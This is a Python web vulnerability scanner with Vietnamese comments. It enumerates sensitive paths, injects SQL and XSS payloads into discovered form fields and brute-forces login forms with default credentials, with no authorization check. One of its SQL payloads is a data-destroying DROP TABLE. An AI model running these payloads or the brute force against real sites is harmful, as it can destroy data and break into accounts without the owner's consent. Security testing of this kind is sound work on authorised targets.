"""
Security Scanner Tool
Tool quét bảo mật và tìm lỗ hổng trên website
"""

import requests
import time
import random
import re
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
import threading
from concurrent.futures import ThreadPoolExecutor
import json
from datetime import datetime

class SecurityScanner:
    """Tool quét bảo mật website"""
    
    def __init__(self, target_url, delay=1, timeout=10, threads=5):
        """
        Khởi tạo scanner
        
        Args:
            target_url: URL mục tiêu
            delay: Thời gian delay giữa các request (giây)
            timeout: Timeout cho mỗi request (giây)
            threads: Số thread để scan song song
        """
        self.target_url = target_url.rstrip('/')
        self.delay = delay
        self.timeout = timeout
        self.threads = threads
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.vulnerabilities = []
        self.results = {
            'target': target_url,
            'scan_time': datetime.now().isoformat(),
            'vulnerabilities': [],
            'info': []
        }
    
    def log_vulnerability(self, vuln_type, description, url, payload=None, severity='Medium'):
        """Ghi log lỗ hổng tìm thấy"""
        vuln = {
            'type': vuln_type,
            'description': description,
            'url': url,
            'payload': payload,
            'severity': severity,
            'timestamp': datetime.now().isoformat()
        }
        self.vulnerabilities.append(vuln)
        self.results['vulnerabilities'].append(vuln)
        print(f"🚨 [{severity}] {vuln_type}: {description}")
        if payload:
            print(f"   Payload: {payload}")
        print(f"   URL: {url}\n")
    
    def log_info(self, info_type, description, url=None):
        """Ghi log thông tin"""
        info = {
            'type': info_type,
            'description': description,
            'url': url,
            'timestamp': datetime.now().isoformat()
        }
        self.results['info'].append(info)
        print(f"ℹ️  {info_type}: {description}")
        if url:
            print(f"   URL: {url}\n")
    
    def make_request(self, url, method='GET', data=None, params=None, headers=None):
        """Thực hiện HTTP request"""
        try:
            if headers:
                self.session.headers.update(headers)
            
            if method.upper() == 'GET':
                response = self.session.get(url, params=params, timeout=self.timeout)
            elif method.upper() == 'POST':
                response = self.session.post(url, data=data, params=params, timeout=self.timeout)
            else:
                response = self.session.request(method, url, data=data, params=params, timeout=self.timeout)
            
            time.sleep(self.delay)
            return response
        except requests.RequestException as e:
            print(f"❌ Request error: {str(e)}")
            return None
    
    def scan_sql_injection(self):
        """Quét lỗ hổng SQL Injection"""
        print("🔍 Scanning for SQL Injection vulnerabilities...")
        
        # Payloads SQL Injection
        sql_payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "' UNION SELECT NULL--",
            "'; DROP TABLE users--",
            "' OR 'x'='x",
            "1' OR '1'='1",
            "admin'--",
            "admin'/*",
            "' OR 1=1#",
            "' OR 'a'='a"
        ]
        
        # Tìm forms trên trang
        response = self.make_request(self.target_url)
        if not response:
            return
        
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        
        for form in forms:
            form_action = form.get('action', '')
            if form_action:
                form_url = urljoin(self.target_url, form_action)
            else:
                form_url = self.target_url
            
            # Tìm input fields
            inputs = form.find_all('input')
            form_data = {}
            
            for input_field in inputs:
                name = input_field.get('name')
                input_type = input_field.get('type', 'text')
                
                if name and input_type in ['text', 'email', 'password', 'search']:
                    form_data[name] = input_field.get('value', '')
            
            # Test SQL injection trên mỗi field
            for field_name in form_data:
                for payload in sql_payloads:
                    test_data = form_data.copy()
                    test_data[field_name] = payload
                    
                    response = self.make_request(form_url, method='POST', data=test_data)
                    if response and self._check_sql_injection_response(response):
                        self.log_vulnerability(
                            'SQL Injection',
                            f'SQL injection found in field "{field_name}"',
                            form_url,
                            payload,
                            'High'
                        )
                        break
    
    def _check_sql_injection_response(self, response):
        """Kiểm tra response có dấu hiệu SQL injection không"""
        sql_errors = [
            'mysql_fetch_array',
            'mysql_num_rows',
            'mysql_query',
            'mysql_error',
            'ORA-01756',
            'Microsoft OLE DB Provider for SQL Server',
            'Microsoft OLE DB Provider for ODBC Drivers',
            'SQLServer JDBC Driver',
            'PostgreSQL query failed',
            'Warning: mysql_',
            'valid MySQL result',
            'MySqlClient\.',
            'SQL syntax.*MySQL',
            'Warning.*mysql_.*',
            'valid MySQL result',
            'MySQLSyntaxErrorException',
            'PostgreSQL.*ERROR',
            'Warning.*pg_.*',
            'valid PostgreSQL result',
            'Npgsql\.',
            'SQLException.*SQLServer',
            'Microsoft.*ODBC.*SQL Server',
            'SQLServer JDBC Driver',
            'SQLServerException',
            'System.Data.SqlClient.SqlException',
            'Unclosed quotation mark after the character string',
            'quoted string not properly terminated'
        ]
        
        response_text = response.text.lower()
        for error in sql_errors:
            if error.lower() in response_text:
                return True
        return False
    
    def scan_xss(self):
        """Quét lỗ hổng XSS"""
        print("🔍 Scanning for XSS vulnerabilities...")
        
        xss_payloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '<svg onload=alert("XSS")>',
            '"><script>alert("XSS")</script>',
            "javascript:alert('XSS')",
            '<iframe src="javascript:alert(\'XSS\')">',
            '<body onload=alert("XSS")>',
            '<input onfocus=alert("XSS") autofocus>',
            '<select onfocus=alert("XSS") autofocus>',
            '<textarea onfocus=alert("XSS") autofocus>'
        ]
        
        # Tìm forms và parameters
        response = self.make_request(self.target_url)
        if not response:
            return
        
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        
        for form in forms:
            form_action = form.get('action', '')
            if form_action:
                form_url = urljoin(self.target_url, form_action)
            else:
                form_url = self.target_url
            
            inputs = form.find_all('input')
            form_data = {}
            
            for input_field in inputs:
                name = input_field.get('name')
                input_type = input_field.get('type', 'text')
                
                if name and input_type in ['text', 'email', 'search', 'textarea']:
                    form_data[name] = input_field.get('value', '')
            
            # Test XSS trên mỗi field
            for field_name in form_data:
                for payload in xss_payloads:
                    test_data = form_data.copy()
                    test_data[field_name] = payload
                    
                    response = self.make_request(form_url, method='POST', data=test_data)
                    if response and payload in response.text:
                        self.log_vulnerability(
                            'XSS (Cross-Site Scripting)',
                            f'XSS vulnerability found in field "{field_name}"',
                            form_url,
                            payload,
                            'High'
                        )
                        break
    
    def scan_directory_enumeration(self):
        """Quét thư mục và file ẩn"""
        print("🔍 Scanning for directories and files...")
        
        common_dirs = [
            'admin', 'administrator', 'login', 'wp-admin', 'phpmyadmin',
            'backup', 'backups', 'config', 'configuration', 'database',
            'db', 'data', 'files', 'uploads', 'images', 'css', 'js',
            'assets', 'static', 'public', 'private', 'secure', 'test',
            'dev', 'development', 'staging', 'api', 'v1', 'v2',
            'docs', 'documentation', 'help', 'support', 'contact',
            'about', 'info', 'status', 'health', 'ping'
        ]
        
        common_files = [
            'robots.txt', 'sitemap.xml', 'crossdomain.xml', 'phpinfo.php',
            'info.php', 'test.php', 'config.php', 'wp-config.php',
            'database.php', 'db.php', 'settings.php', 'config.ini',
            'web.config', '.htaccess', '.env', '.git', 'README.md',
            'CHANGELOG.md', 'LICENSE', 'composer.json', 'package.json',
            'yarn.lock', 'package-lock.json', 'Gemfile', 'requirements.txt'
        ]
        
        def check_url(url):
            response = self.make_request(url)
            if response and response.status_code == 200:
                self.log_info('Directory/File Found', f'Found: {url}', url)
        
        # Scan directories
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            for directory in common_dirs:
                url = f"{self.target_url}/{directory}/"
                executor.submit(check_url, url)
        
        # Scan files
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            for file in common_files:
                url = f"{self.target_url}/{file}"
                executor.submit(check_url, url)
    
    def scan_headers(self):
        """Quét security headers"""
        print("🔍 Scanning security headers...")
        
        response = self.make_request(self.target_url)
        if not response:
            return
        
        security_headers = {
            'X-Frame-Options': 'Prevents clickjacking attacks',
            'X-Content-Type-Options': 'Prevents MIME type sniffing',
            'X-XSS-Protection': 'XSS protection',
            'Strict-Transport-Security': 'HTTPS enforcement',
            'Content-Security-Policy': 'Content Security Policy',
            'Referrer-Policy': 'Referrer policy',
            'Permissions-Policy': 'Permissions policy'
        }
        
        missing_headers = []
        for header, description in security_headers.items():
            if header not in response.headers:
                missing_headers.append(f"{header}: {description}")
        
        if missing_headers:
            self.log_vulnerability(
                'Missing Security Headers',
                'Missing important security headers',
                self.target_url,
                '\n'.join(missing_headers),
                'Medium'
            )
        else:
            self.log_info('Security Headers', 'All security headers present')
    
    def scan_http_methods(self):
        """Quét HTTP methods được phép"""
        print("🔍 Scanning HTTP methods...")
        
        methods = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH', 'HEAD', 'OPTIONS', 'TRACE']
        allowed_methods = []
        
        for method in methods:
            response = self.make_request(self.target_url, method=method)
            if response and response.status_code not in [405, 501]:
                allowed_methods.append(method)
        
        if 'TRACE' in allowed_methods:
            self.log_vulnerability(
                'HTTP TRACE Method',
                'TRACE method is enabled (potential XST vulnerability)',
                self.target_url,
                'TRACE',
                'Low'
            )
        
        if 'PUT' in allowed_methods or 'DELETE' in allowed_methods:
            self.log_info('HTTP Methods', f'Potentially dangerous methods enabled: {", ".join([m for m in allowed_methods if m in ["PUT", "DELETE"]])}')
    
    def scan_ssl_tls(self):
        """Quét SSL/TLS configuration"""
        print("🔍 Scanning SSL/TLS configuration...")
        
        if not self.target_url.startswith('https://'):
            self.log_vulnerability(
                'No HTTPS',
                'Website does not use HTTPS',
                self.target_url,
                None,
                'High'
            )
            return
        
        try:
            response = self.make_request(self.target_url)
            if response:
                # Kiểm tra redirect từ HTTP sang HTTPS
                http_url = self.target_url.replace('https://', 'http://')
                http_response = self.make_request(http_url)
                if http_response and http_response.status_code not in [301, 302]:
                    self.log_vulnerability(
                        'No HTTP to HTTPS Redirect',
                        'HTTP version is accessible without redirect to HTTPS',
                        http_url,
                        None,
                        'Medium'
                    )
        except:
            pass
    
    def brute_force_login(self, username_list=None, password_list=None):
        """Brute force login form"""
        print("🔍 Attempting brute force login...")
        
        if not username_list:
            username_list = ['admin', 'administrator', 'root', 'user', 'test', 'demo']
        
        if not password_list:
            password_list = ['admin', 'password', '123456', 'root', 'test', 'demo', '12345', '123456789']
        
        # Tìm login form
        response = self.make_request(self.target_url)
        if not response:
            return
        
        soup = BeautifulSoup(response.text, 'html.parser')
        forms = soup.find_all('form')
        
        login_form = None
        for form in forms:
            inputs = form.find_all('input')
            has_username = any(inp.get('type') in ['text', 'email'] for inp in inputs)
            has_password = any(inp.get('type') == 'password' for inp in inputs)
            
            if has_username and has_password:
                login_form = form
                break
        
        if not login_form:
            self.log_info('Login Form', 'No login form found')
            return
        
        form_action = login_form.get('action', '')
        if form_action:
            form_url = urljoin(self.target_url, form_action)
        else:
            form_url = self.target_url
        
        # Tìm input fields
        inputs = login_form.find_all('input')
        username_field = None
        password_field = None
        
        for input_field in inputs:
            name = input_field.get('name', '').lower()
            input_type = input_field.get('type', 'text')
            
            if input_type in ['text', 'email'] and ('user' in name or 'email' in name or 'login' in name):
                username_field = input_field.get('name')
            elif input_type == 'password':
                password_field = input_field.get('name')
        
        if not username_field or not password_field:
            self.log_info('Login Form', 'Could not identify username/password fields')
            return
        
        # Thực hiện brute force
        for username in username_list:
            for password in password_list:
                form_data = {
                    username_field: username,
                    password_field: password
                }
                
                response = self.make_request(form_url, method='POST', data=form_data)
                if response and self._check_login_success(response, username, password):
                    self.log_vulnerability(
                        'Weak Credentials',
                        f'Found valid credentials: {username}:{password}',
                        form_url,
                        f'{username}:{password}',
                        'Critical'
                    )
                    return
    
    def _check_login_success(self, response, username, password):
        """Kiểm tra đăng nhập có thành công không"""
        # Kiểm tra redirect
        if response.status_code in [301, 302]:
            return True
        
        # Kiểm tra nội dung trang
        success_indicators = [
            'dashboard', 'welcome', 'logout', 'profile', 'settings',
            'admin panel', 'control panel', 'management'
        ]
        
        response_text = response.text.lower()
        for indicator in success_indicators:
            if indicator in response_text:
                return True
        
        # Kiểm tra không có thông báo lỗi
        error_indicators = [
            'invalid', 'incorrect', 'wrong', 'failed', 'error',
            'denied', 'unauthorized', 'forbidden'
        ]
        
        for indicator in error_indicators:
            if indicator in response_text:
                return False
        
        return False
    
    def run_full_scan(self):
        """Chạy quét toàn diện"""
        print(f"🚀 Starting security scan for: {self.target_url}")
        print("=" * 60)
        
        start_time = time.time()
        
        # Chạy các scan
        self.scan_headers()
        self.scan_http_methods()
        self.scan_ssl_tls()
        self.scan_directory_enumeration()
        self.scan_sql_injection()
        self.scan_xss()
        self.brute_force_login()
        
        end_time = time.time()
        scan_duration = end_time - start_time
        
        print("=" * 60)
        print(f"✅ Scan completed in {scan_duration:.2f} seconds")
        print(f"📊 Found {len(self.vulnerabilities)} vulnerabilities")
        
        # Lưu kết quả
        self.save_results()
        
        return self.results
    
    def save_results(self):
        """Lưu kết quả scan"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"scan_results_{timestamp}.json"
        
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(self.results, f, indent=2, ensure_ascii=False)
        
        print(f"💾 Results saved to: {filename}")

def main():
    """Hàm main để chạy scanner"""
    print("🔒 Security Scanner Tool")
    print("=" * 30)
    
    target_url = input("Enter target URL: ").strip()
    if not target_url:
        target_url = "http://localhost:8000"
    
    if not target_url.startswith(('http://', 'https://')):
        target_url = 'http://' + target_url
    
    delay = float(input("Enter delay between requests (seconds) [1]: ") or "1")
    threads = int(input("Enter number of threads [5]: ") or "5")
    
    scanner = SecurityScanner(target_url, delay=delay, threads=threads)
    
    try:
        results = scanner.run_full_scan()
        
        print("\n📋 Summary:")
        print(f"Target: {results['target']}")
        print(f"Vulnerabilities found: {len(results['vulnerabilities'])}")
        print(f"Info items: {len(results['info'])}")
        
    except KeyboardInterrupt:
        print("\n⏹️ Scan stopped by user")
    except Exception as e:
        print(f"❌ Error: {str(e)}")

if __name__ == "__main__":
    main()
